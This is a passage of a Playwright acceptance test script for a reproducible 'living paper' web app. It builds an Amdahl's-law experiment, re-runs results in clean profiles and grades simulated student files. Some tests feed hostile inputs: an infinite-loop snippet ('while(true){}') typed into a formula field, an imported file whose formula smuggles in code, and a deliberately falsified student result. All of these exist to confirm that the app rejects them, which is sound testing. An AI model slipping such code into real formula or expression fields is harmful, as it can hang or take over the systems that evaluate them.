  const w = await importFile(page, wrong);
  eq(R, 'Wrong recorded result: the file is self-consistent and passes the content check', 'ok', w.status);
  await openImported(page);
  const wid = await versionId(page);
  record(R, 'Wrong recorded result: it is a different version id (the content differs)', `not ${ids.v1}`, wid, wid !== ids.v1);
  await page.click('[data-testid="guess-skip"]');
  await page.waitForSelector('[data-testid="net-after"]');
  const wv = await verifyHere(page);
  eq(R, 'Wrong recorded result: status of the independent re-run', 'mismatch', wv.status);
  eq(R, 'Wrong recorded result: headline of the re-run', 'Baseline does not reproduce', wv.headline);
  eq(R, "Wrong recorded result: T_new, publisher's record", '70', row(wv, 'baseline', 'T_new').rec);
  eq(R, 'Wrong recorded result: T_new, computed here just now', '80', row(wv, 'baseline', 'T_new').mine);
  eq(R, 'Wrong recorded result: the T_new item is judged a mismatch', 'false', row(wv, 'baseline', 'T_new').pass);
  eq(R, 'Wrong recorded result: T_old matches in both sets', '65/65/true', `${row(wv, 'baseline', 'T_old').rec}/${row(wv, 'baseline', 'T_old').mine}/${row(wv, 'baseline', 'T_old').pass}`);
  has(R, 'Wrong recorded result: the earlier success mark is not carried over', 'earlier "success" mark is not carried over', wv.panelText);
  has(R, 'Wrong recorded result: the top of the page goes by the re-run on this machine', 'Latest independent re-run on this machine: Re-run does not match', await text(page, '[data-testid="origin"]'));
  await view(page, '14-failure-wrong-recorded-result', '[data-testid="verify-panel"]');
  const wv2 = await verifyHere(page);
  eq(R, 'Trying again: still a mismatch', 'mismatch', wv2.status);
  eq(R, 'Trying again: the failed record is kept, so there are two verification records', 2, await page.locator('[data-testid="verification"][data-status="mismatch"]').count());

  // 5. a "formula" that smuggles in arbitrary code
  const e = await importFile(page, evil);
  eq(R, 'Formula with code: the file is self-consistent and can be imported for reading', 'ok', e.status);
  has(R, 'Formula with code: the import already says it cannot be executed', 'the work content cannot be executed', e.text);
  await openImported(page);
  const ev = await verifyHere(page);
  eq(R, 'Formula with code: status of the independent re-run', 'exec-error', ev.status);
  await ctx.close();
}

// ============================================================================
// Dave creates the Amdahl experiment from blank
// ============================================================================
const AMDAHL = {
  title: 'Give a program eight cores: is it eight times faster?',
  question: 'If you give a program eight cores, does it run eight times faster?',
  intro: 'Split the work of a program into two parts: a serial part that has to be done in order, and a parallel part that can be shared among several processors at the same time.',
  sources: [
    {
      kind: 'original-research', year: '1967',
      title: 'Validity of the single processor approach to achieving large scale computing capabilities',
      authors: 'Gene M. Amdahl', url: 'https://doi.org/10.1145/1465482.1465560',
      locator: 'Proceedings of the AFIPS Spring Joint Computer Conference, 1967, pp. 483–485',
      excerpt: '',
      excerptNote: 'This work carries no original wording from the paper: the text could not be checked when the work was created. The paper argues qualitatively and does not write out the formula used below. Follow the link to read it.',
    },
    {
      kind: 'worked-example', year: 'online tutorial, accessed November 2026',
      title: 'Introduction to Parallel Computing Tutorial',
      authors: 'Lawrence Livermore National Laboratory (LLNL)', url: 'https://hpc.llnl.gov/documentation/tutorials/introduction-parallel-computing-tutorial',
      locator: 'Subsection "Amdahl\'s Law" (under "Potential Benefits, Limits and Costs of Parallel Programming")',
      excerpt: 'can be incorporated by dividing the parallel portion by N',
      excerptNote: 'The tutorial gives the idealised formula speedup = 1 / (P/N + S), where P is the parallel fraction, N the number of processors and S the serial fraction. This work writes S as s, N as p, and P as 1 − s.',
    },
  ],
  assumptions: [
    'Fixed workload: the total amount of work does not change when processors are added.',
    'The parallel part is shared out ideally: p processors share it evenly, so it takes 1/p of the time.',
    'No overhead: communication, synchronisation and scheduling cost nothing.',
  ],
  parameters: [
    { name: 's', label: 'Serial fraction', unit: '', kind: 'real', min: '0', max: '1', step: '', baseline: '0', note: 'The share of the program that must run serially.' },
    { name: 'p', label: 'Processors', unit: 'processors', kind: 'integer', min: '1', max: '64', step: '', baseline: '8', note: '' },
  ],
  output: { name: 'S', label: 'Speedup', unit: '×', expr: '1 / (s + (1 - s)/p)', note: 'Take the single-processor time as 1. The serial part takes s and the parallel part takes (1 − s)/p.' },
  claims: [
    {
      text: 'By the idealised formula, a fully parallel program (s = 0) runs exactly 8 times faster on 8 processors.', quantifier: 'instance', provenance: 'adapter',
      predicate: 'S == 8', author: 'Dave (derived from the LLNL tutorial formula)', scope: 'Only this one example: s = 0, p = 8.', sourceIndex: 1, locator: 'The formula in the subsection "Amdahl\'s Law"', quote: '',
      at: { s: '0', p: '8' }, expected: { S: '8' },
    },
    {
      text: 'As long as there is a serial part (s > 0), the speedup never exceeds 1/s, however many processors are added.', quantifier: 'forall', provenance: 'adapter',
      predicate: 's == 0 or S <= 1/s', author: "Dave (a formula for Amdahl's argument)", scope: 'The whole adjustable domain of this work. The paper argues qualitatively and does not write this expression.', sourceIndex: 0, locator: 'The argument of the whole paper, pp. 483–485', quote: '',
    },
  ],
  baselineExpected: { S: '8' },
  checkpoints: [
    { label: 'four processors, a quarter serial', inputs: { s: '0.25', p: '4' }, expected: { S: '16/7' } },
    { label: 'eight processors, a quarter serial', inputs: { s: '0.25', p: '8' }, expected: { S: '32/11' } },
  ],
  challenge: 'Change the serial fraction from 0 to 0.25, then raise the processors from 4 to 8. What happens?',
  guessPrompt: 'Take a guess: how many times faster does a fully parallel program run on 8 cores?',
  guesses: [['exactly 8 times', 'S == 8'], ['less than 8 times', 'S < 8'], ['more than 8 times', 'S > 8']],
  derivation: 'Take the single-processor time as 1. The serial part takes s. The parallel part, 1 − s, takes (1 − s)/p when p processors share it evenly. The total time is s + (1 − s)/p, so the speedup is S = 1 / (s + (1 − s)/p). As p grows, S approaches 1/s but never exceeds it.',
  license: 'The 1967 paper by Amdahl and the LLNL tutorial belong to their respective rights holders; this work carries only locators and one short excerpt. The original research (a qualitative argument) and the idealised formula used here are marked separately. The content of this work itself may be adapted with attribution.',
};

async function roleDave() {
  const R = 'Dave (second author, from blank)';
  const { ctx, page } = await openProfile('dave');
  await expectBlank(R, page);
  await setName(page, 'Dave');
  await page.click('[data-testid="new-blank"]');
  const F = (p) => `[data-field="${p}"]`;
  await page.waitForSelector(F('title'));
  const fill = (p, v) => page.fill(F(p), v);
  const fillName = async (p, v) => { await page.fill(F(p), v); await page.locator(F(p)).dispatchEvent('change'); };
  const add = async (key, firstField) => { await page.click(`[data-add="${key}"]`); await page.waitForSelector(F(firstField)); };

  await fill('title', AMDAHL.title);
  await fill('question', AMDAHL.question);
  await fill('intro', AMDAHL.intro);
  eq(R, 'Studio: a blank draft uses the generic view (no dedicated route or view for this work)', 'generic', await page.inputValue(F('view')));

  for (const [i, s] of AMDAHL.sources.entries()) {
    await add('sources', `sources.${i}.title`);
    await page.selectOption(F(`sources.${i}.kind`), s.kind);
    for (const k of ['year', 'title', 'authors', 'url', 'locator', 'excerpt', 'excerptNote']) await fill(`sources.${i}.${k}`, s[k]);
  }
  for (const [i, a] of AMDAHL.assumptions.entries()) {
    await add('assumptions', `assumptions.${i}.text`);
    await fill(`assumptions.${i}.text`, a);
  }
  for (const [i, p] of AMDAHL.parameters.entries()) {
    await add('parameters', `parameters.${i}.name`);
    await fillName(`parameters.${i}.name`, p.name);
    await page.waitForSelector(F(`parameters.${i}.label`));
    await page.selectOption(F(`parameters.${i}.kind`), p.kind);
    for (const k of ['label', 'unit', 'min', 'max', 'step', 'baseline', 'note']) await fill(`parameters.${i}.${k}`, p[k]);
  }
  await add('outputs', 'outputs.0.name');
  await fillName('outputs.0.name', AMDAHL.output.name);
  await page.waitForSelector(F('outputs.0.expr'));
  for (const k of ['label', 'unit', 'note']) await fill(`outputs.0.${k}`, AMDAHL.output[k]);
  for (const id of ['A1', 'A2', 'A3']) await page.check(`[data-check="outputs.0.assumptionIds:${id}"]`);

  // a formula error must be reported on the field it belongs to
  await fill('outputs.0.expr', '1 / (s + (1 - s)/q)');
  await page.waitForFunction(() => document.querySelector('[data-error-for="outputs.0.expr"]')?.textContent.includes('not defined yet'));
  has(R, 'Studio: a formula that uses an undefined variable is flagged under the formula field', 'Uses the variable "q", which is not defined yet', await text(page, '[data-error-for="outputs.0.expr"]'));
  await fill('outputs.0.expr', 'while(true){}');
  await page.waitForFunction(() => document.querySelector('[data-error-for="outputs.0.expr"]')?.textContent.includes('Unrecognised character'));
  has(R, 'Studio: a loop or code written into a formula is refused', 'Unrecognised character "{"', await text(page, '[data-error-for="outputs.0.expr"]'));
  await view(page, '15-dave-studio-formula-error', F('outputs.0.expr'));
  await fill('outputs.0.expr', AMDAHL.output.expr);

  for (const [i, c] of AMDAHL.claims.entries()) {
    await add('claims', `claims.${i}.text`);
    await page.selectOption(F(`claims.${i}.quantifier`), c.quantifier);
    await page.waitForSelector(F(`claims.${i}.text`));
    await page.selectOption(F(`claims.${i}.provenance`), c.provenance);
    await page.selectOption(F(`claims.${i}.sourceId`), `S${c.sourceIndex + 1}`);
    for (const k of ['text', 'predicate', 'author', 'scope', 'locator', 'quote']) await fill(`claims.${i}.${k}`, c[k]);
    if (c.at) {
      for (const [n, v] of Object.entries(c.at)) await fill(`claims.${i}.at.${n}`, v);
      for (const [n, v] of Object.entries(c.expected)) await fill(`claims.${i}.expectedText.${n}`, v);
    }
  }
  await fill('baseline.expectedText.S', AMDAHL.baselineExpected.S);
  await fill('tolerance.abs', '1e-9');
  eq(R, 'Studio: the only evidence type offered is model derivation (it cannot be labelled a hardware measurement)', 'Model derivation / deterministic computation', (await page.$$eval(`${F('baseline.evidenceType')} option`, (os_) => os_.map((o) => o.textContent))).join('|'));
  for (const [i, k] of AMDAHL.checkpoints.entries()) {
    await add('checkpoints', `checkpoints.${i}.label`);
    await fill(`checkpoints.${i}.label`, k.label);
    for (const [n, v] of Object.entries(k.inputs)) await fill(`checkpoints.${i}.inputs.${n}`, v);
    for (const [n, v] of Object.entries(k.expected)) await fill(`checkpoints.${i}.expectedText.${n}`, v);
  }
  await fill('challenge.prompt', AMDAHL.challenge);
  await fill('challenge.guessPrompt', AMDAHL.guessPrompt);
  for (const [i, [label, when]] of AMDAHL.guesses.entries()) {
    await add('guessOptions', `challenge.guessOptions.${i}.label`);
    await fill(`challenge.guessOptions.${i}.label`, label);
    await fill(`challenge.guessOptions.${i}.when`, when);
  }
  await fill('derivation', AMDAHL.derivation);
  await fill('license', AMDAHL.license);

  await page.waitForSelector('[data-testid="no-errors"]');
  has(R, 'Studio: the preview shows the opening question readers will see', AMDAHL.question, await text(page, '[data-testid="preview"]'));
  has(R, 'Studio: the preview shows the guess options', 'less than 8 times', await text(page, '[data-testid="preview"]'));
  await page.click('[data-testid="run-baseline"]');
  await page.waitForSelector('[data-testid="baseline-check"]');
  eq(R, 'Studio: the baseline and the two checkpoints reproduce on this machine', 'consistent', await page.getAttribute('[data-testid="baseline-check"]', 'data-status'));
  await view(page, '16-dave-studio-run-baseline', '[data-testid="baseline-check"]');
  await fill('meta.contribution', 'Entered the idealised Amdahl formula from blank: two sources marked separately, three assumptions, three acceptance points; published generation 1.');
  await page.click('[data-testid="publish-version"]');
  await page.waitForSelector('[data-testid="version-id"]');
  ids.amdahl = await versionId(page);
  record(R, 'Publish: a stable version id is produced', 'lpv- plus 16 hex digits', ids.amdahl, /^lpv-[0-9a-f]{16}$/.test(ids.amdahl));
  eq(R, 'The reader page uses the generic route #/v/<version>', `#/v/${ids.amdahl}`, await page.evaluate(() => location.hash));

  await page.click('[data-testid="guess-0"]');
  await page.waitForSelector('[data-testid="guess-feedback"]');
  eq(R, 's=0, p=8: S', '8', await outRaw(page, 'S'));
  has(R, 'The result table carries the unit', '×', await text(page, '[data-testid="results-table"]'));
  await recompute(page, { s: '0.25', p: '4' }, 'p = 4');
  const s1 = Number(await outRaw(page, 'S'));
  record(R, 's=0.25, p=4: |S − 16/7| ≤ 1e-9', `${16 / 7}`, `${s1} (difference ${Math.abs(s1 - 16 / 7)})`, Math.abs(s1 - 16 / 7) <= 1e-9);
  await recompute(page, { s: '0.25', p: '8' }, 'p = 8');
  const s2 = Number(await outRaw(page, 'S'));
  record(R, 's=0.25, p=8: |S − 32/11| ≤ 1e-9', `${32 / 11}`, `${s2} (difference ${Math.abs(s2 - 32 / 11)})`, Math.abs(s2 - 32 / 11) <= 1e-9);
  await waitVerdict(page, 'C2', 'p = 8');
  eq(R, 'Verdict C2 (for all inputs): holds here, which is not a proof', 'holds-here', await verdictCode(page, 'C2'));
  eq(R, 'Verdict C1 (the instance s=0, p=8): conditions changed, the sentence is not tested', 'changed', await verdictCode(page, 'C1'));
  await view(page, '17-dave-amdahl-reader-view', '[data-testid="question"]');
  await page.fill('[data-testid="input-p"]', '3.5');
  await page.click('[data-testid="recompute"]');
  await page.waitForSelector('[data-testid="domain-error"]');
  has(R, 'Processors set to 3.5: refused by the whole-number constraint', 'p = 3.5 is not a whole number', await text(page, '[data-testid="domain-error"]'));
  files.D = await exportHere(page, R, 'dave');
  await ctx.close();

  // recompute in a clean environment
  const R2 = "Frank (clean environment, recomputes Dave's work)";
  const c2 = await openProfile('frank');
  await expectBlank(R2, c2.page);
  await setName(c2.page, 'Frank');
  const imp = await importFile(c2.page, files.D);
  eq(R2, "Import Dave's file: passes the content check", 'ok', imp.status);
  await openImported(c2.page);
  eq(R2, 'The work opened is the version Dave published', ids.amdahl, await versionId(c2.page));
  const v = await verifyHere(c2.page);
  eq(R2, 'Independent re-run: overall status', 'consistent', v.status);
  ids.amdahlChecks = [];
  for (const [id, cond, exact, exactText] of [['baseline', 's = 0, p = 8', 8, '8'], ['K1', 's = 0.25, p = 4', 16 / 7, '16/7'], ['K2', 's = 0.25, p = 8', 32 / 11, '32/11']]) {
    const r = row(v, id, 'S');
    const diff = Math.abs(Number(r.mine) - exact);
    ids.amdahlChecks.push({ target: id, inputs: cond, exact: exactText, recorded: r.rec, recomputed: r.mine, tolerance: r.tol, difference: diff, pass: r.pass === 'true' });
    record(R2, `Recompute ${id} (${cond}): recorded value ${r.rec}, tolerance ${r.tol}`, `|computed here − ${exactText}| ≤ 1e-9, judged a match`, `computed here ${r.mine}, difference ${diff}, judged ${r.pass === 'true' ? 'a match' : 'a mismatch'}`, diff <= 1e-9 && r.pass === 'true');
  }
  await view(c2.page, '18-frank-amdahl-clean-re-run', '[data-testid="verify-panel"]');
  await c2.page.click('[data-testid="guess-skip"]');
  await c2.page.waitForSelector('[data-testid="credits"]');
  const cr = await text(c2.page, '[data-testid="credits"]');
  has(R2, 'Bylines: the author of the original research', 'Original paper author Gene M. Amdahl', cr);
  has(R2, 'Bylines: the origin of the tutorial formula is listed separately', 'Textbook or tutorial author Lawrence Livermore National Laboratory', cr);
  has(R2, 'Bylines: the work author Dave', 'Work author Dave (self-declared)', cr);
  has(R2, 'Source S1 says plainly that it carries no original wording', 'This source carries no original wording with the work', await text(c2.page, '[data-testid="source-S1"]'));
  await c2.ctx.close();
}

// ============================================================================
// Teacher's review desk: a class of branches, the same version, a batch re-run
// ============================================================================
async function simulatedStudent(v1, { name, N, statement, tamper }) {
  const spec = v1.body.spec;
  const res = execute(spec, { N });
  const at = new Date().toISOString();
  const run = await makeRun({ versionId: v1.id, result: res, name, purpose: 'explore', now: at });
  const outputs = { ...res.outputs };
  if (tamper) outputs.T_new += 3;
  const finding = await makeFinding({ versionId: v1.id, claimId: 'C2', type: 'observation', statement, inputs: res.inputs, runId: run.id, observation: `Observation at N = ${N} cars.`, judgments: [], explanation: null, name, now: at });
  const built = branchSpec(spec, { inputs: res.inputs, outputs });
  const child = await makeChildVersion({
    parent: v1, spec: built.spec, name, role: 'brancher', contribution: `Changed the total traffic to ${N} cars and published a finding.`, changeNote: statement,
    branch: { type: 'observation', statement, findingId: finding.id, claimId: 'C2', fromInputs: { N: 4000 }, toInputs: res.inputs }, now: at,
  });
  return JSON.stringify(await buildPackage({ headId: child.id, versions: [v1, child], runs: [run], findings: [finding], exportedBy: name, exportedAt: at }), null, 1);
}

async function roleTeacher() {
  const R = 'Teacher (review desk)';
  const v1 = (await readPackage(await fs.readFile(files.A, 'utf8'))).head;
  const dir = path.join(OUT, 'simulated-students');
  await fs.mkdir(dir, { recursive: true });
  const grace = path.join(dir, 'student-grace.lpaper.json');
  await fs.writeFile(grace, await simulatedStudent(v1, { name: 'Grace', N: 3500, statement: 'At 3500 cars the new road still makes everyone slower, only by less.' }));
  const heidi = path.join(dir, 'student-heidi-wrong-record.lpaper.json');
  await fs.writeFile(heidi, await simulatedStudent(v1, { name: 'Heidi', N: 2500, statement: 'At 2500 cars the new road makes everyone faster.', tamper: true }));

  const { ctx, page } = await openProfile('teacher');
  await expectBlank(R, page);
  await setName(page, 'Teacher');
  await importFile(page, files.A);
  await go(page, `#/desk/${ids.v1}`, '[data-testid="desk-files"]');
  eq(R, "Review desk: the assignment version is Alice's generation 1", ids.v1, await text(page, '[data-testid="desk-base-id"]'));
  await page.setInputFiles('[data-testid="desk-files"]', [files.B, grace, heidi, files.fixtures.damaged, files.D]);
  await page.waitForSelector('[data-testid="desk-table"] tbody tr:nth-child(3)');
  await page.waitForFunction(() => document.querySelectorAll('[data-testid="desk-table"] tbody tr[data-status="unverified"]').length === 0);
  const count = (k) => page.getAttribute(`[data-testid="desk-count-${k}"]`, 'data-count');
  eq(R, 'Five files taken in at once: branches based on this version', '3', await count('total'));
  eq(R, 'Branches whose re-run is consistent (Bob, Grace)', '2', await count('consistent'));
  eq(R, 'Branches whose re-run does not match (Heidi recorded a wrong result)', '1', await count('bad'));
  eq(R, 'Files in the batch that failed the content check (the damaged file)', '1', await count('failed-files'));
  eq(R, 'Files in the batch not based on this version (the Amdahl work)', '1', await count('foreign'));
  const st = (name) => page.getAttribute(`[data-testid="desk-table"] tr[data-student="${name}"]`, 'data-status');
  eq(R, 'Bob: re-run on this machine', 'consistent', await st('Bob'));
  eq(R, 'Grace: re-run on this machine', 'consistent', await st('Grace'));
  eq(R, "Heidi: re-run on this machine (the success mark in the student's file is not carried over)", 'mismatch', await st('Heidi'));
  has(R, 'Heidi: conclusion of the re-run', 'Baseline does not reproduce', await text(page, '[data-testid="desk-table"] tr[data-student="Heidi"]'));
  has(R, 'Bob: the table shows the conditions he changed', 'Changed Total traffic (N) from 4000 to 2000 cars', await text(page, '[data-testid="desk-table"] tr[data-student="Bob"]'));
  await view(page, '19-teacher-review-desk', '[data-testid="desk-summary"]');
  await page.click('[data-testid="desk-verify-all"]');
  await page.waitForSelector('.toast:has-text("Re-ran 3 branches")');
  eq(R, '"Re-run all again": the three branches are recomputed and Heidi is still a mismatch', 'consistent/consistent/mismatch', `${await st('Bob')}/${await st('Grace')}/${await st('Heidi')}`);
  const [download] = await Promise.all([page.waitForEvent('download'), page.click('[data-testid="desk-export-csv"]')]);
  const csvDir = path.join(OUT, 'teacher');
  await fs.mkdir(csvDir, { recursive: true });
  const csvPath = path.join(csvDir, download.suggestedFilename());
  await download.saveAs(csvPath);
  const csv = await fs.readFile(csvPath, 'utf8');
  const lineCount = csv.trim().split(/\r?\n/).length;
  record(R, 'Class summary CSV: a header plus 3 student rows', '4 lines', `${lineCount} lines`, lineCount === 4);
  has(R, "Class summary CSV: contains Heidi's mismatch", 'Baseline does not reproduce', csv);
  files.csv = csvPath;
  await ctx.close();
}

// ============================================================================
async function main() {
  const startedAt = new Date().toISOString();
  await fs.rm(OUT, { recursive: true, force: true });
  await fs.mkdir(SHOTS, { recursive: true });
  profilesDir = await fs.mkdtemp(path.join(os.tmpdir(), 'living-paper-e2e-'));

  const server = createServer();
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  BASE = `http://localhost:${server.address().port}`;

  const NAMES = { chrome: 'Google Chrome', msedge: 'Microsoft Edge' };
  let browserInfo = '';
  if (WANTED_CHANNEL) {
    channel = WANTED_CHANNEL;
    const probe = await chromium.launch({ channel, headless: true });
    browserInfo = `${NAMES[channel] ?? channel} ${probe.version()}`;
    await probe.close();
  } else {
    try {
      const probe = await chromium.launch({ channel: 'chrome', headless: true });
      browserInfo = `Google Chrome ${probe.version()}`;
      await probe.close();
    } catch {
      channel = 'msedge';
      const probe = await chromium.launch({ channel, headless: true });
      browserInfo = `Microsoft Edge ${probe.version()}`;
      await probe.close();
    }
  }
  console.log(`Browser: ${browserInfo} (${HEADED ? 'headed' : 'headless'}), address: ${BASE}`);

  let crashed = null;
  try {
    await roleAlice();
    await roleBob();
    await roleCarol();
    await roleErin();
    await roleInspector();
    await roleDave();
    await roleTeacher();
  } catch (e) {
    crashed = e;
    console.error('The acceptance script stopped:', e);
  }
  server.close();
  await fs.rm(profilesDir, { recursive: true, force: true }).catch(() => {});

  if (UPDATE_SAMPLES && !crashed && !steps.some((s) => !s.pass) && !pageErrors.length && files.A && files.D) {
    const samples = path.join(ROOT, 'samples');
    await fs.mkdir(samples, { recursive: true });
    const old = JSON.parse(await fs.readFile(path.join(samples, 'index.json'), 'utf8'));
    const paper = (await readPackage(await fs.readFile(files.A, 'utf8'))).head.body.spec.paper;
    if (!paper?.quoteCheck?.total || paper.quoteCheck.total !== paper.quoteCheck.found) throw new Error('The issuing browser must check the chapter excerpts before updating the sample.');
    const a = path.basename(files.A);
    const d = path.basename(files.D);
    await fs.copyFile(files.A, path.join(samples, a));
    await fs.copyFile(files.D, path.join(samples, d));
    await fs.writeFile(path.join(samples, 'index.json'), `${JSON.stringify([
      { file: a, paperSha256: paper.sha256, title: 'Add a road to the city: who gets home sooner?', question: 'If you could build this road for free, would everyone get home faster?', note: 'Nine scenes follow the textbook figures and the traffic model. Signed by Alice in the studio.' },
      { file: d, title: 'Give a program eight cores: is it eight times faster?', question: 'If you give a program eight cores, does it run eight times faster?', note: 'Parallel computing · idealised Amdahl formula · generation 1, signed Dave. Entered from a blank form and exported by "Dave" during the browser acceptance run.' },
    ], null, 1)}\n`);
    for (const { file } of old) {
      if (path.basename(file) === file && file.endsWith('.lpaper.json') && file !== a && file !== d) {
        await fs.rm(path.join(samples, file), { force: true });
      }
    }
    console.log(`Samples updated: samples/${a}, samples/${d}`);
  }

  const failed = steps.filter((s) => !s.pass);
  const rel = (p) => (p ? path.relative(ROOT, p).replace(/\\/g, '/') : null);
  const results = {
    startedAt, finishedAt: new Date().toISOString(), browser: browserInfo, headless: !HEADED,
    isolation: 'Every role uses a brand-new Chrome user-data directory (launchPersistentContext); nothing is shared between them',
    total: steps.length, passed: steps.length - failed.length, failed: failed.length,
    crashed: crashed ? String(crashed.stack ?? crashed) : null, pageErrors, ids,
    files: { alice: rel(files.A), bob: rel(files.B), carol: rel(files.C), dave: rel(files.D), classSummary: rel(files.csv), failureSamples: Object.fromEntries(Object.entries(files.fixtures ?? {}).map(([k, v]) => [k, rel(v)])) },
    steps,
  };
  await fs.writeFile(path.join(ROOT, 'acceptance', `e2e-results${SUFFIX}.json`), `${JSON.stringify(results, null, 1)}\n`);

  // every check as a table, generated from what actually happened
  const cell = (s) => String(s).replace(/\|/g, '\\|').replace(/\n/g, ' ');
  const md = [
    '# Browser checks (generated)',
    '',
    `Generated by \`node e2e/run.mjs${process.argv.slice(2).length ? ` ${process.argv.slice(2).join(' ')}` : ''}\` on ${results.finishedAt}. Browser: ${browserInfo}, ${HEADED ? 'headed' : 'headless'}. ${results.isolation}.`,
    '',
    `**${results.passed} of ${results.total} checks passed; ${results.failed} failed; ${pageErrors.length} page errors.**${crashed ? ' The script stopped early, so later checks were not run.' : ''}`,
    '',
  ];
  let lastRole = '';
  for (const s of steps) {
    if (s.role !== lastRole) {
      md.push('', `## ${s.role}`, '', '| Result | Check | Expected | Actual |', '| --- | --- | --- | --- |');
      lastRole = s.role;
    }
    md.push(`| ${s.pass ? 'pass' : '**FAIL**'} | ${cell(s.step)} | ${cell(s.expected)} | ${cell(s.actual)} |`);
  }
  await fs.writeFile(path.join(ROOT, 'acceptance', `browser-checks${SUFFIX}.md`), `${md.join('\n')}\n`);

  console.log(`\n${steps.length} checks: ${steps.length - failed.length} passed, ${failed.length} failed; ${pageErrors.length} page errors.`);
  for (const f of failed) console.log(`  FAIL [${f.role}] ${f.step}`);
  for (const e of pageErrors) console.log(`  page error: ${e}`);
  process.exit(crashed || failed.length || pageErrors.length ? 1 : 0);
}

main();
